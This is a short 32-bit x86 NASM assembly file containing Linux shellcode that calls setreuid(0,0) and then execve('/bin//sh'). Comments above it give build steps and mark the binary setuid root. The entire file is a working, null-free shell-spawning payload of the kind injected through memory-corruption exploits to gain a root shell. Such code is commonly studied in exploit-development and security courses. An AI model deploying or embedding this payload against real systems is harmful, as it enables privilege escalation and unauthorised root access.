; 32bit setreuid(0,0) execve /bin/sh
; nasm -f elf binsh.asm
; ld binsh.o -o binsh
; sudo chown root binsh
; sudo chmod +s ./binsh
; ./binsh
section .text
  global _start
    _start:
      xor eax, eax
      mov al, 0x46
      xor ebx, ebx
      xor ecx, ecx
      int 0x80
      xor eax, eax
      push eax
      push 0x68732f2f
      push 0x6e69622f
      mov ebx, esp
      push eax
      push ebx
      mov ecx, esp
      cdq
      mov al, 0xb
      int 0x80
